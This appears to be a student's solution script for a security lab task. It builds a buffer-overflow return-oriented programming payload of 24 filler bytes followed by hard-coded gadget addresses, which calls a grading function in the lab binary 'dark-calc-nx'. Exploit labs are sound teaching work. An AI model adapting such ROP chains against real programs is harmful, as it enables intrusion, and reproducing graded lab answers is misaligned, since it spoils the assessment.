#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
from struct import pack

POP_RDI_RET = 0x401A33 
RET         = 0x401A34
GRADE_EVAL  = 0x401978
EXIT_PLT    = 0x4016E0

payload  = b"A" * 24
payload += pack("<Q", POP_RDI_RET)
payload += pack("<Q", 4)
payload += pack("<Q", RET) 
payload += pack("<Q", GRADE_EVAL)
payload += pack("<Q", RET) 
payload += pack("<Q", EXIT_PLT)
payload += b"\n" 

sys.stdout.buffer.write(payload)
